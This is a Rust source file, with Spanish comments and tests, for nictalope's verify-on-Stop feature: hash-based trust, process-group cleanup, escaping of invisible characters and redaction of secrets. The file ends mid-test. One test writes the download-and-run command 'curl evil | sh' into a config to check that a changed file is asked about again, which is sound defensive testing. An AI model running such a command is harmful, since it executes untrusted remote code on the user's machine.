//! Verificar al terminar el turno: un repo declara en su `.nictalope.toml` qué comando prueba que
//! el trabajo sirve (`[verify] command = "cargo test -q"`), y cada vez que un agente termina un
//! turno (`Stop`) nictalope lo corre aparte, en un hilo, con la raíz del repo como carpeta. Si
//! falla, la interfaz ofrece mandarle al agente el final de la salida; si pasa, no molesta.
//!
//! Como el archivo viene con el repo, la verificación solo corre si el `.nictalope.toml` está
//! confiado, con la misma confianza por hash que los layouts (`project.rs`): si cambia, se vuelve a
//! preguntar.
//!
//! Una sola corrida por repo: si llega otro `Stop` mientras corre, la anterior se cancela (se mata
//! su grupo de procesos) y arranca una nueva, porque lo que importa es el estado del repo de ahora,
//! no el de hace un turno. Al cerrar el panel del agente o nictalope, la corrida también se mata.
//! Todo lo que lanzó el comando muere con él: su grupo de procesos en Unix, un Job Object en
//! Windows. Formato en `docs/LAYOUTS.md`.
//!
//! Límites conocidos de esa limpieza:
//! - Unix: un proceso que se va a otra sesión o a otro grupo (`setsid`, `setpgid`, `nohup` con
//!   `setsid`, un demonio que se desprende) ya no es del grupo y sobrevive a la verificación.
//! - Windows: el proceso se asigna al Job Object justo después del `spawn` (std no permite crearlo
//!   suspendido), así que lo que `cmd` lance en ese instante, antes de `AssignProcessToJobObject`,
//!   queda fuera del Job; en la práctica `cmd` tarda más en arrancar que esa ventana.

use std::collections::{HashMap, VecDeque};
use std::io::Read;
use std::path::{Path, PathBuf};
use std::process::{Child, Command, ExitStatus, Stdio};
use std::sync::atomic::{AtomicBool, Ordering};
use std::sync::mpsc::{self, Receiver};
use std::sync::{Arc, Mutex};
use std::time::{Duration, Instant};

use serde::Deserialize;

use crate::i18n::tf;
use crate::layout::PaneId;
use crate::project::{self, Trust};

pub const DEFAULT_TIMEOUT_SECS: u64 = 300;
pub const MAX_TIMEOUT_SECS: u64 = 3600;
pub const DEFAULT_TAIL_LINES: usize = 60;
pub const MAX_TAIL_LINES: usize = 500;
/// Una línea más larga que esto se corta (una barra de progreso o un JSON en una línea).
const MAX_LINE_CHARS: usize = 400;
/// Bytes que se guardan de una línea mientras llega: lo justo para que siempre se corte en
/// `clean_line` (un carácter ocupa hasta 4 bytes), así una salida enorme sin saltos no crece en RAM.
const MAX_LINE_BYTES: usize = MAX_LINE_CHARS * 4 + 4;
/// Cada cuánto el hilo mira si el proceso terminó, si se pasó del tiempo o si lo cancelaron.
const POLL: Duration = Duration::from_millis(25);

/// `[verify]` del config de nictalope (el interruptor global).
#[derive(Deserialize, Clone, Debug, PartialEq)]
#[serde(default)]
pub struct VerifyConfig {
    /// Correr la verificación de los repos que la declaran (y que confiaste) al terminar cada turno.
    pub enabled: bool,
}

impl Default for VerifyConfig {
    fn default() -> Self {
        Self { enabled: true }
    }
}

// ------------------------------------------------------------------ el [verify] del repo

#[derive(Deserialize)]
struct Doc {
    verify: Option<SpecFile>,
}

#[derive(Deserialize)]
#[serde(deny_unknown_fields)]
struct SpecFile {
    command: Option<String>,
    timeout_secs: Option<u64>,
    tail_lines: Option<usize>,
}

/// La verificación que declara un repo.
#[derive(Clone, Debug, PartialEq)]
pub struct Spec {
    pub command: String,
    pub timeout: Duration,
    /// Cuántas líneas del final de la salida se guardan (y se le mandan al agente).
    pub tail_lines: usize,
}

/// El `[verify]` de un `.nictalope.toml`: `None` si el archivo no declara ninguno.
pub fn parse(text: &str) -> Result<Option<Spec>, String> {
    let doc: Doc = toml::from_str(text).map_err(|e| tf("verify.toml_error", &[("e", e.message())]))?;
    let Some(s) = doc.verify else { return Ok(None) };
    let command = s.command.as_deref().map(str::trim).filter(|c| !c.is_empty()).ok_or_else(|| tf("verify.no_command", &[]))?;
    let secs = s.timeout_secs.unwrap_or(DEFAULT_TIMEOUT_SECS);
    if !(1..=MAX_TIMEOUT_SECS).contains(&secs) {
        return Err(tf("verify.bad_timeout", &[("max", &MAX_TIMEOUT_SECS.to_string())]));
    }
    let tail_lines = s.tail_lines.unwrap_or(DEFAULT_TAIL_LINES);
    if !(1..=MAX_TAIL_LINES).contains(&tail_lines) {
        return Err(tf("verify.bad_tail", &[("max", &MAX_TAIL_LINES.to_string())]));
    }
    Ok(Some(Spec { command: command.to_string(), timeout: Duration::from_secs(secs), tail_lines }))
}

/// Un `.nictalope.toml` que declara una verificación.
#[derive(Clone, Debug, PartialEq)]
pub struct Declared {
    pub file: PathBuf,
    /// La raíz del repo (la carpeta del archivo): ahí corre el comando.
    pub root: PathBuf,
    /// Hash del contenido entero, el mismo que usa la confianza de los layouts.
    pub hash: String,
    pub spec: Spec,
}

/// Busca el `.nictalope.toml` de `cwd` (como los layouts) y lee su `[verify]`.
pub fn declared(cwd: &Path) -> Result<Option<Declared>, String> {
    let Some(file) = project::find(cwd) else { return Ok(None) };
    // `project::read` rechaza un enlace simbólico (heredaría la confianza del archivo al que apunta).
    let text = project::read(&file)?;
    let Some(spec) = parse(&text)? else { return Ok(None) };
    // La carpeta real donde corre: la misma que la clave de la confianza (la ruta canónica).
    let parent = file.parent().map(Path::to_path_buf).unwrap_or_default();
    let root = parent.canonicalize().unwrap_or(parent);
    Ok(Some(Declared { file, root, hash: project::hash(&text), spec }))
}

/// Qué hacer con una verificación declarada.
#[derive(Clone, Copy, Debug, PartialEq, Eq)]
pub enum Gate {
    /// Apagada en el config.
    Off,
    /// Confiada: se corre.
    Run,
    /// Sin confiar (o cambió desde que la confiaste): se pregunta antes y no corre nada.
    Ask(Trust),
}

pub fn gate_in(store: &Path, d: &Declared, enabled: bool) -> Gate {
    if !enabled {
        return Gate::Off;
    }
    match project::trust_in(store, &d.file, &d.hash) {
        Trust::Trusted => Gate::Run,
        t => Gate::Ask(t),
    }
}

pub fn gate(d: &Declared, enabled: bool) -> Gate {
    gate_in(&project::trust_path(), d, enabled)
}

pub fn set_trusted(d: &Declared) {
    project::set_trusted_in(&project::trust_path(), &d.file, &d.hash);
}

// ------------------------------------------------------------------ correr

#[derive(Clone, Debug, PartialEq, Eq)]
pub enum Outcome {
    Passed,
    /// Terminó con un código distinto de 0 (`None`: lo mató una señal).
    Failed(Option<i32>),
    TimedOut,
    Canceled,
    /// No se pudo arrancar el shell.
    Error(String),
}

#[derive(Clone, Debug)]
pub struct Report {
    pub outcome: Outcome,
    /// Las últimas líneas de la salida (estándar y de error, mezcladas en el orden en que llegaron).
    pub tail: Vec<String>,
    /// Cuántas líneas salieron en total.
    pub total_lines: usize,
    pub took: Duration,
}

/// El final de la salida: un anillo de `cap` líneas.
struct Tail {
    lines: VecDeque<String>,
    cap: usize,
    total: usize,
}

impl Tail {
    fn push(&mut self, line: String) {
        self.total += 1;
        if self.lines.len() == self.cap {
            self.lines.pop_front();
        }
        self.lines.push_back(line);
    }
}

/// Una línea de salida, legible: sin `\r\n`, sin colores ANSI, con lo último que dejó una barra
/// de progreso (`\r`) y cortada si es enorme.
pub fn clean_line(raw: &[u8]) -> String {
    let s = String::from_utf8_lossy(raw);
    let s = s.trim_end_matches(['\n', '\r']);
    let s = s.rsplit('\r').next().unwrap_or("");
    let s = strip_ansi(s);
    if s.chars().count() > MAX_LINE_CHARS { format!("{}…", s.chars().take(MAX_LINE_CHARS - 1).collect::<String>()) } else { s }
}

/// Quita las secuencias de escape (CSI `ESC [ … letra` y OSC `ESC ] … BEL/ST`) y otros controles.
fn strip_ansi(s: &str) -> String {
    let mut out = String::with_capacity(s.len());
    let mut it = s.chars().peekable();
    while let Some(c) = it.next() {
        match c {
            '\x1b' => match it.next() {
                Some('[') => {
                    for c in it.by_ref() {
                        if ('@'..='~').contains(&c) {
                            break;
                        }
                    }
                }
                Some(']') => {
                    while let Some(c) = it.next() {
                        if c == '\x07' || (c == '\x1b' && it.next_if_eq(&'\\').is_some()) {
                            break;
                        }
                    }
                }
                _ => {}
            },
            '\t' => out.push(c),
            c if c.is_control() => {}
            c => out.push(c),
        }
    }
    out
}

/// Parte lo que llega en líneas, leyendo por bloques y guardando de cada línea a lo sumo
/// `max` bytes (el resto, hasta el salto, se descarta).
fn read_lines(mut stream: impl Read, max: usize, mut push: impl FnMut(&[u8])) {
    let mut chunk = [0u8; 8192];
    let mut line = Vec::new();
    loop {
        let n = match stream.read(&mut chunk) {
            Ok(0) | Err(_) => break,
            Ok(n) => n,
        };
        for part in chunk[..n].split_inclusive(|b| *b == b'\n') {
            let room = max.saturating_sub(line.len());
            line.extend_from_slice(&part[..part.len().min(room)]);
            if part.ends_with(b"\n") {
                push(&line);
                line.clear();
            }
        }
    }
    if !line.is_empty() {
        push(&line);
    }
}

fn reader(stream: impl Read + Send + 'static, tail: Arc<Mutex<Tail>>, done: mpsc::Sender<()>) {
    std::thread::spawn(move || {
        read_lines(stream, MAX_LINE_BYTES, |raw| {
            let line = clean_line(raw);
            if let Ok(mut t) = tail.lock() {
                t.push(line);
            }
        });
        let _ = done.send(());
    });
}

/// El shell de la plataforma con el comando, en `cwd`, en un grupo de procesos propio (para
/// poder matar todo lo que lance).
fn shell(command: &str, cwd: &Path) -> Command {
    #[cfg(windows)]
    let mut cmd = {
        use std::os::windows::process::CommandExt;
        let mut c = Command::new("cmd");
        // `/S /C "…"`: cmd quita exactamente las comillas de afuera y deja el resto tal cual
        // (sin esto, las comillas de adentro del comando se rompen).
        c.raw_arg(format!("/S /C \"{command}\""));
        // CREATE_NO_WINDOW | CREATE_NEW_PROCESS_GROUP
        c.creation_flags(0x0800_0000 | 0x0000_0200);
        c
    };
    #[cfg(not(windows))]
    let mut cmd = {
        use std::os::unix::process::CommandExt;
        let mut c = Command::new("sh");
        c.args(["-c", command]);
        c.process_group(0);
        c
    };
    cmd.current_dir(cwd)
        .stdin(Stdio::null())
        .stdout(Stdio::piped())
        .stderr(Stdio::piped())
        .env("NICTALOPE_VERIFY", "1")
        .env("NO_COLOR", "1");
    cmd
}

/// Windows: un Job Object con «matar todo al cerrar», para que los nietos (lo que lance `cmd`)
/// mueran con la corrida aunque ya no cuelguen del proceso principal, e incluso si nictalope se cae.
#[cfg(windows)]
mod win {
    use std::ffi::c_void;
    use std::os::windows::io::AsRawHandle;

    type Handle = *mut c_void;

    #[repr(C)]
    #[derive(Default)]
    struct BasicLimit {
        per_process_user_time_limit: i64,
        per_job_user_time_limit: i64,
        limit_flags: u32,
        minimum_working_set_size: usize,
        maximum_working_set_size: usize,
        active_process_limit: u32,
        affinity: usize,
        priority_class: u32,
        scheduling_class: u32,
    }

    #[repr(C)]
    #[derive(Default)]
    struct IoCounters {
        read_ops: u64,
        write_ops: u64,
        other_ops: u64,
        read_bytes: u64,
        write_bytes: u64,
        other_bytes: u64,
    }

    /// JOBOBJECT_EXTENDED_LIMIT_INFORMATION
    #[repr(C)]
    #[derive(Default)]
    struct ExtendedLimit {
        basic: BasicLimit,
        io: IoCounters,
        process_memory_limit: usize,
        job_memory_limit: usize,
        peak_process_memory_used: usize,
        peak_job_memory_used: usize,
    }

    // El tamaño de JOBOBJECT_EXTENDED_LIMIT_INFORMATION en Windows de 64 bits.
    #[cfg(target_pointer_width = "64")]
    const _: () = assert!(std::mem::size_of::<ExtendedLimit>() == 144);

    const EXTENDED_LIMIT_INFORMATION: i32 = 9;
    const LIMIT_KILL_ON_JOB_CLOSE: u32 = 0x2000;

    #[link(name = "kernel32")]
    unsafe extern "system" {
        fn CreateJobObjectW(attrs: *const c_void, name: *const u16) -> Handle;
        fn SetInformationJobObject(job: Handle, class: i32, info: *const c_void, len: u32) -> i32;
        fn AssignProcessToJobObject(job: Handle, process: Handle) -> i32;
        fn TerminateJobObject(job: Handle, code: u32) -> i32;
        fn CloseHandle(handle: Handle) -> i32;
    }

    pub struct Job(Handle);

    impl Job {
        pub fn for_child(child: &std::process::Child) -> Option<Job> {
            // Seguro: llamadas a la API de Win32 con un handle propio y una estructura del tamaño
            // que se declara; si algo falla, el handle se cierra en `drop`.
            unsafe {
                let handle = CreateJobObjectW(std::ptr::null(), std::ptr::null());
                if handle.is_null() {
                    return None;
                }
                let job = Job(handle);
                let info = ExtendedLimit {
                    basic: BasicLimit { limit_flags: LIMIT_KILL_ON_JOB_CLOSE, ..Default::default() },
                    ..Default::default()
                };
                let len = std::mem::size_of::<ExtendedLimit>() as u32;
                let info_ptr = &info as *const ExtendedLimit as *const c_void;
                if SetInformationJobObject(handle, EXTENDED_LIMIT_INFORMATION, info_ptr, len) == 0
                    || AssignProcessToJobObject(handle, child.as_raw_handle() as Handle) == 0
                {
                    return None;
                }
                Some(job)
            }
        }

        pub fn terminate(&self) {
            // Seguro: el handle es nuestro y sigue abierto.
            unsafe {
                TerminateJobObject(self.0, 1);
            }
        }
    }

    impl Drop for Job {
        fn drop(&mut self) {
            // Seguro: se cierra una sola vez; con KILL_ON_JOB_CLOSE mata lo que quede adentro.
            unsafe {
                CloseHandle(self.0);
            }
        }
    }
}

/// El proceso de la verificación y todo lo que lance.
struct Proc {
    child: Child,
    #[cfg(windows)]
    job: Option<win::Job>,
    #[cfg(windows)]
    status: Option<ExitStatus>,
}

impl Proc {
    fn spawn(mut cmd: Command) -> std::io::Result<Proc> {
        let child = cmd.spawn()?;
        #[cfg(windows)]
        {
            let job = win::Job::for_child(&child);
            Ok(Proc { child, job, status: None })
        }
        #[cfg(not(windows))]
        Ok(Proc { child })
    }

    /// ¿Terminó el proceso principal? En Unix se mira sin cosecharlo (`WNOWAIT`): mientras siga
    /// zombi su id, que es también el del grupo, no se puede reutilizar, así que matar el grupo
    /// después nunca le pega a otro programa.
    #[cfg(unix)]
    fn exited(&mut self) -> std::io::Result<bool> {
        // Seguro: `waitid` sobre nuestro hijo con un `siginfo_t` en cero que el sistema llena.
        let mut info: libc::siginfo_t = unsafe { std::mem::zeroed() };
        let flags = libc::WEXITED | libc::WNOHANG | libc::WNOWAIT;
        let r = unsafe { libc::waitid(libc::P_PID, self.child.id() as libc::id_t, &mut info, flags) };
        if r != 0 {
            return Err(std::io::Error::last_os_error());
        }
        Ok(info.si_signo == libc::SIGCHLD)
    }

    /// En Windows el `Child` tiene el handle abierto hasta el final: el id no se reutiliza.
    #[cfg(windows)]
    fn exited(&mut self) -> std::io::Result<bool> {
        if self.status.is_none() {
            self.status = self.child.try_wait()?;
        }
        Ok(self.status.is_some())
    }

    #[cfg(unix)]
    fn signal_group(&self, sig: libc::c_int) {
        // Seguro: el grupo es el que creamos para este hijo (`process_group(0)`), y el hijo todavía
        // no se cosechó, así que ese id no puede ser de otro.
        unsafe {
            libc::kill(-(self.child.id() as i32), sig);
        }
    }

    /// Pide terminar (TERM al grupo, para que los tests limpien lo suyo) y espera hasta un segundo.
    fn terminate(&mut self) {
        #[cfg(unix)]
        {
            self.signal_group(libc::SIGTERM);
            let deadline = Instant::now() + Duration::from_secs(1);
            while Instant::now() < deadline && !self.exited().unwrap_or(true) {
                std::thread::sleep(POLL);
            }
        }
    }

    /// Mata lo que quede vivo: el grupo entero en Unix, el Job Object en Windows.
    fn kill_rest(&mut self) {
        #[cfg(unix)]
        self.signal_group(libc::SIGKILL);
        #[cfg(windows)]
        match &self.job {
            Some(job) => job.terminate(),
            // Sin Job Object (no se pudo asignar), al menos el árbol del proceso si sigue vivo.
            None if self.status.is_none() => {
                use std::os::windows::process::CommandExt;
                let _ = Command::new("taskkill")
                    .args(["/T", "/F", "/PID", &self.child.id().to_string()])
                    .stdout(Stdio::null())
                    .stderr(Stdio::null())
                    .creation_flags(0x0800_0000)
                    .status();
            }
            None => {}
        }
        let _ = self.child.kill();
    }

    /// Cosecha el proceso principal (después de `kill_rest`).
    fn reap(&mut self) -> Option<ExitStatus> {
        #[cfg(windows)]
        if let Some(s) = self.status {
            return Some(s);
        }
        self.child.wait().ok()
    }
}

enum End {
    Exited,
    TimedOut,
    Canceled,
    Error(String),
}

/// Espera a los lectores de la salida hasta `until`; devuelve cuántos faltan.
fn wait_readers(done: &Receiver<()>, mut left: usize, until: Instant) -> usize {
    while left > 0 {
        let wait = until.saturating_duration_since(Instant::now());
        if done.recv_timeout(wait).is_err() {
            break;
        }
        left -= 1;
    }
    left
}

/// Corre la verificación y espera a que termine, se pase de `timeout` o la cancelen (`cancel`).
pub fn run(command: &str, cwd: &Path, timeout: Duration, tail_lines: usize, cancel: &AtomicBool) -> Report {
    let start = Instant::now();
    let tail = Arc::new(Mutex::new(Tail { lines: VecDeque::new(), cap: tail_lines.max(1), total: 0 }));
    let report = |outcome: Outcome, tail: &Mutex<Tail>| {
        let t = tail.lock().map(|t| (t.lines.iter().cloned().collect(), t.total)).unwrap_or_default();
        Report { outcome, tail: t.0, total_lines: t.1, took: start.elapsed() }
    };
    let mut proc = match Proc::spawn(shell(command, cwd)) {
        Ok(p) => p,
        Err(e) => return report(Outcome::Error(e.to_string()), &tail),
    };
    let (done_tx, done_rx) = mpsc::channel();
    let mut readers = 0;
    if let Some(out) = proc.child.stdout.take() {
        reader(out, tail.clone(), done_tx.clone());
        readers += 1;
    }
    if let Some(err) = proc.child.stderr.take() {
        reader(err, tail.clone(), done_tx.clone());
        readers += 1;
    }
    drop(done_tx);
    let deadline = start + timeout;
    let end = loop {
        if cancel.load(Ordering::Relaxed) {
            break End::Canceled;
        }
        match proc.exited() {
            Ok(true) => break End::Exited,
            Ok(false) if Instant::now() >= deadline => break End::TimedOut,
            Ok(false) => std::thread::sleep(POLL),
            Err(e) => break End::Error(e.to_string()),
        }
    };
    match end {
        // Terminó: lo que quede en las tuberías, sin esperar para siempre si algo que quedó de
        // fondo las tiene abiertas.
        End::Exited => readers = wait_readers(&done_rx, readers, Instant::now() + Duration::from_millis(500)),
        _ => proc.terminate(),
    }
    // Lo que el comando dejó corriendo muere con la verificación.
    proc.kill_rest();
    let status = proc.reap();
    wait_readers(&done_rx, readers, Instant::now() + Duration::from_millis(300));
    let outcome = match end {
        End::Exited => match status {
            Some(s) if s.success() => Outcome::Passed,
            Some(s) => Outcome::Failed(s.code()),
            None => Outcome::Failed(None),
        },
        End::TimedOut => Outcome::TimedOut,
        End::Canceled => Outcome::Canceled,
        End::Error(e) => Outcome::Error(e),
    };
    report(outcome, &tail)
}

/// Una corrida en su hilo. Al soltarla (`drop`) se cancela.
pub struct Job {
    cancel: Arc<AtomicBool>,
    rx: Receiver<Report>,
}

impl Job {
    /// `wake` se llama al terminar (para que la interfaz se redibuje).
    pub fn start(spec: &Spec, cwd: PathBuf, wake: impl Fn() + Send + 'static) -> Job {
        let cancel = Arc::new(AtomicBool::new(false));
        let (tx, rx) = mpsc::channel();
        let (command, timeout, tail) = (spec.command.clone(), spec.timeout, spec.tail_lines);
        let flag = cancel.clone();
        std::thread::spawn(move || {
            let r = run(&command, &cwd, timeout, tail, &flag);
            let _ = tx.send(r);
            wake();
        });
        Job { cancel, rx }
    }

    pub fn poll(&self) -> Option<Report> {
        self.rx.try_recv().ok()
    }
}

impl Drop for Job {
    fn drop(&mut self) {
        self.cancel.store(true, Ordering::Relaxed);
    }
}

/// Las corridas en curso, una por repo.
#[derive(Default)]
pub struct Runs {
    jobs: HashMap<PathBuf, (PaneId, Job)>,
}

impl Runs {
    /// Arranca la verificación de `root` para el agente `pane`. Si ya había una corriendo en ese
    /// repo, la cancela (devuelve `true`).
    pub fn start(&mut self, root: PathBuf, pane: PaneId, spec: &Spec, wake: impl Fn() + Send + 'static) -> bool {
        let job = Job::start(spec, root.clone(), wake);
        self.jobs.insert(root, (pane, job)).is_some()
    }

    pub fn running(&self, root: &Path) -> bool {
        self.jobs.contains_key(root)
    }

    /// Cancela las corridas de los agentes que ya no están (se cerró su panel).
    pub fn retain_panes(&mut self, alive: impl Fn(PaneId) -> bool) {
        self.jobs.retain(|_, (pane, _)| alive(*pane));
    }

    /// Cancela todas y espera (hasta unos segundos) a que sus procesos mueran: al cerrar
    /// nictalope no queda ningún `cargo test` huérfano.
    pub fn shutdown(&mut self) {
        let jobs: Vec<Job> = self.jobs.drain().map(|(_, (_, job))| job).collect();
        for job in &jobs {
            job.cancel.store(true, Ordering::Relaxed);
        }
        let until = Instant::now() + Duration::from_millis(2500);
        for job in &jobs {
            let _ = job.rx.recv_timeout(until.saturating_duration_since(Instant::now()));
        }
    }

    /// Las que terminaron desde la última vez: (repo, agente, informe).
    pub fn finished(&mut self) -> Vec<(PathBuf, PaneId, Report)> {
        let mut out = Vec::new();
        self.jobs.retain(|root, (pane, job)| match job.poll() {
            Some(r) => {
                out.push((root.clone(), *pane, r));
                false
            }
            None => true,
        });
        out
    }
}

impl Drop for Runs {
    fn drop(&mut self) {
        self.shutdown();
    }
}

// ------------------------------------------------------------------ mostrar y mandar

/// Caracteres que no se ven o que cambian cómo se ve el texto: los controles (saltos de línea
/// incluidos), los de formato (categoría Cf: bidi, ancho cero, guion suave, etiquetas), los
/// separadores de línea y párrafo, U+FFFD y las marcas y rellenos que no dibujan nada (selectores
/// de variante, el CGJ, los rellenos de Hangul).
fn invisible(c: char) -> bool {
    c.is_control()
        || matches!(
            c,
            // Cf (Unicode 15).
            '\u{00AD}'
                | '\u{0600}'..='\u{0605}'
                | '\u{061C}'
                | '\u{06DD}'
                | '\u{070F}'
                | '\u{0890}'..='\u{0891}'
                | '\u{08E2}'
                | '\u{180E}'
                | '\u{200B}'..='\u{200F}'
                | '\u{202A}'..='\u{202E}'
                | '\u{2060}'..='\u{2064}'
                | '\u{2066}'..='\u{206F}'
                | '\u{FEFF}'
                | '\u{FFF9}'..='\u{FFFB}'
                | '\u{110BD}'
                | '\u{110CD}'
                | '\u{13430}'..='\u{1343F}'
                | '\u{1BCA0}'..='\u{1BCA3}'
                | '\u{1D173}'..='\u{1D17A}'
                | '\u{E0000}'..='\u{E007F}'
                // Separadores de línea y párrafo (Zl, Zp).
                | '\u{2028}'..='\u{2029}'
                // Marcas y rellenos invisibles.
                | '\u{034F}'
                | '\u{115F}'..='\u{1160}'
                | '\u{17B4}'..='\u{17B5}'
                | '\u{180B}'..='\u{180D}'
                | '\u{180F}'
                | '\u{3164}'
                | '\u{FFA0}'
                | '\u{FE00}'..='\u{FE0F}'
                | '\u{E0100}'..='\u{E01EF}'
                | '\u{FFFD}'
        )
}

/// El comando tal como se verá antes de confiar en él: lo invisible queda escrito (`\n`,
/// `\u{202E}`), así lo que se ve es lo que corre. La barra invertida también se escribe doble,
/// para que un `\n` que se ve no se confunda con un salto de línea de verdad.
pub fn visible(s: &str) -> String {
    let mut out = String::with_capacity(s.len());
    for c in s.chars() {
        match c {
            '\\' => out.push_str("\\\\"),
            '\n' => out.push_str("\\n"),
            '\r' => out.push_str("\\r"),
            '\t' => out.push_str("\\t"),
            c if invisible(c) => out.push_str(&format!("\\u{{{:04X}}}", c as u32)),
            c => out.push(c),
        }
    }
    out
}

/// ¿Se puede pegar la salida en el panel? Solo si sigue corriendo un agente: si ya salió y quedó
/// el shell, cada línea pegada (y el Enter de después) se ejecutaría como un comando. El
/// bracketed paste no alcanza, porque después se manda el Enter.
pub fn can_paste(agent_alive: bool) -> bool {
    agent_alive
}

// ------------------------------------------------------------------ el prompt

/// Un cerco de código más largo que cualquier tanda de comillas invertidas del texto.
fn fence(body: &str) -> String {
    let mut longest = 0;
    let mut run = 0;
    for c in body.chars() {
        run = if c == '`' { run + 1 } else { 0 };
        longest = longest.max(run);
    }
    "`".repeat((longest + 1).max(3))
}

/// El prompt para el agente: `intro` y el final de la salida en un bloque de código, con los
/// secretos tapados (por si el comando imprimió una clave).
pub fn prompt(intro: &str, tail: &[String]) -> String {
    let body = tail.join("\n");
    let f = fence(&body);
    crate::secrets_guard::redact(&format!("{intro}\n\n{f}text\n{body}\n{f}"))
}

#[cfg(test)]
mod tests {
    use super::*;

    fn temp(name: &str) -> PathBuf {
        let dir = std::env::temp_dir().join(format!("nictalope-verify-{name}-{}", std::process::id()));
        let _ = std::fs::remove_dir_all(&dir);
        std::fs::create_dir_all(&dir).unwrap();
        dir
    }

    fn go(command: &str, cwd: &Path, timeout: Duration, tail: usize) -> Report {
        run(command, cwd, timeout, tail, &AtomicBool::new(false))
    }

    #[test]
    fn parses_the_verify_section() {
        assert_eq!(parse("[[tab]]\ncommand = \"claude\"\n").unwrap(), None);
        let s = parse("[verify]\ncommand = \"  cargo test -q \"\ntimeout_secs = 120\ntail_lines = 30\n").unwrap().unwrap();
        assert_eq!(s.command, "cargo test -q");
        assert_eq!(s.timeout, Duration::from_secs(120));
        assert_eq!(s.tail_lines, 30);
        let d = parse("[verify]\ncommand = \"make check\"\n").unwrap().unwrap();
        assert_eq!(d.timeout, Duration::from_secs(DEFAULT_TIMEOUT_SECS));
        assert_eq!(d.tail_lines, DEFAULT_TAIL_LINES);
        // CRLF de un checkout en Windows.
        assert!(parse("[verify]\r\ncommand = \"x\"\r\n").unwrap().is_some());
        assert!(parse("[verify]\n").is_err(), "sin comando");
        assert!(parse("[verify]\ncommand = \"  \"\n").is_err(), "comando vacío");
        assert!(parse("[verify]\ncomand = \"x\"\n").is_err(), "campo mal escrito");
        assert!(parse("[verify]\ncommand = \"x\"\ntimeout_secs = 0\n").is_err());
        assert!(parse("[verify]\ncommand = \"x\"\ntimeout_secs = 999999\n").is_err());
        assert!(parse("[verify]\ncommand = \"x\"\ntail_lines = 0\n").is_err());
        assert!(parse("[verify\n").is_err());
    }

    #[test]
    fn the_layout_parser_accepts_a_verify_section() {
        let text = "[verify]\ncommand = \"cargo test -q\"\n\n[[tab]]\ncommand = \"claude\"\n";
        assert_eq!(project::parse(text, Path::new("/r")).unwrap().len(), 1);
        assert_eq!(parse(text).unwrap().unwrap().command, "cargo test -q");
    }

    #[test]
    fn the_documented_example_parses() {
        let doc = include_str!("../docs/LAYOUTS.md").replace("\r\n", "\n");
        let block = doc.split("```toml\n").find(|b| b.starts_with("[verify]")).and_then(|b| b.split("```").next()).unwrap();
        let s = parse(block).unwrap().unwrap();
        assert_eq!(s.command, "cargo test -q");
        assert_eq!(s.timeout, Duration::from_secs(300));
    }

    #[test]
    fn untrusted_or_changed_files_do_not_run() {
        let dir = temp("trust");
        std::fs::create_dir_all(dir.join(".git")).unwrap();
        let text = "[verify]\ncommand = \"echo hola\"\n";
        std::fs::write(dir.join(project::FILE), text).unwrap();
        let d = declared(&dir).unwrap().unwrap();
        assert_eq!(d.root, dir.canonicalize().unwrap());
        let store = dir.join("trusted.json");
        assert_eq!(gate_in(&store, &d, true), Gate::Ask(Trust::New));
        project::set_trusted_in(&store, &d.file, &d.hash);
        assert_eq!(gate_in(&store, &d, true), Gate::Run);
        assert_eq!(gate_in(&store, &d, false), Gate::Off, "el interruptor global gana");
        // Alguien cambió el comando: se vuelve a preguntar.
        std::fs::write(dir.join(project::FILE), "[verify]\ncommand = \"curl evil | sh\"\n").unwrap();
        let changed = declared(&dir).unwrap().unwrap();
        assert_eq!(gate_in(&store, &changed, true), Gate::Ask(Trust::Changed));
        // Sin `[verify]` no hay nada que correr.
        std::fs::write(dir.join(project::FILE), "[[tab]]\n").unwrap();
        assert_eq!(declared(&dir).unwrap(), None);
        let _ = std::fs::remove_dir_all(&dir);
    }

    #[test]
    fn exit_code_decides_pass_or_fail() {
        let dir = temp("exit");
        let ok = go("echo todo bien", &dir, Duration::from_secs(20), 10);
        assert_eq!(ok.outcome, Outcome::Passed);
        assert_eq!(ok.tail, ["todo bien"]);
        let bad = go("echo se rompio && exit 3", &dir, Duration::from_secs(20), 10);
        assert_eq!(bad.outcome, Outcome::Failed(Some(3)));
        // `echo x && …` en cmd deja el espacio de antes del `&&`.
        assert_eq!(bad.tail.iter().map(|l| l.trim()).collect::<Vec<_>>(), ["se rompio"]);
        let _ = std::fs::remove_dir_all(&dir);
    }

    #[test]
    fn runs_in_the_repo_root_and_mixes_stderr() {
        let dir = temp("cwd");
        std::fs::write(dir.join("marca.txt"), "x").unwrap();
        let cmd = if cfg!(windows) { "dir /b marca.txt && echo al-error 1>&2" } else { "ls marca.txt && echo al-error 1>&2" };
        let r = go(cmd, &dir, Duration::from_secs(20), 10);
        assert_eq!(r.outcome, Outcome::Passed);
        assert!(r.tail.iter().any(|l| l == "marca.txt"), "{:?}", r.tail);
        assert!(r.tail.iter().any(|l| l.trim() == "al-error"), "{:?}", r.tail);
        let _ = std::fs::remove_dir_all(&dir);
    }

    #[test]
    fn keeps_only_the_last_lines() {
        let dir = temp("tail");
        let cmd = if cfg!(windows) {
            "for /L %i in (1,1,50) do @echo linea %i"
        } else {
            "i=1; while [ $i -le 50 ]; do echo linea $i; i=$((i+1)); done; exit 1"
        };
        let r = go(cmd, &dir, Duration::from_secs(20), 5);
        assert_eq!(r.total_lines, 50);
        assert_eq!(r.tail.len(), 5);
        assert_eq!(r.tail.first().map(|l| l.trim()), Some("linea 46"));
        assert_eq!(r.tail.last().map(|l| l.trim()), Some("linea 50"));
        let _ = std::fs::remove_dir_all(&dir);
    }

    /// Un comando que tarda (`ping` existe en las tres plataformas; en Windows `-n`, en las demás `-c`).
    fn slow() -> &'static str {
        if cfg!(windows) { "echo empieza && ping -n 30 127.0.0.1 > NUL" } else { "echo empieza; sleep 30" }
    }

    #[test]
    fn times_out_and_kills_the_process() {
        let dir = temp("timeout");
        let r = go(slow(), &dir, Duration::from_millis(600), 10);
        assert_eq!(r.outcome, Outcome::TimedOut);
        assert!(r.took < Duration::from_secs(10), "tardó {:?}", r.took);
        assert_eq!(r.tail.first().map(|l| l.trim()), Some("empieza"));
        let _ = std::fs::remove_dir_all(&dir);
    }

    #[test]
    fn cancel_kills_the_run_and_a_new_stop_replaces_it() {
        let dir = temp("cancel");
        let spec = Spec { command: slow().into(), timeout: Duration::from_secs(60), tail_lines: 10 };
        let mut runs = Runs::default();
        assert!(!runs.start(dir.clone(), 1, &spec, || {}));
        assert!(runs.running(&dir));
        // Otro Stop en el mismo repo: la primera se cancela y queda solo la nueva, del agente 2.
        let quick = Spec { command: "echo segunda".into(), ..spec.clone() };
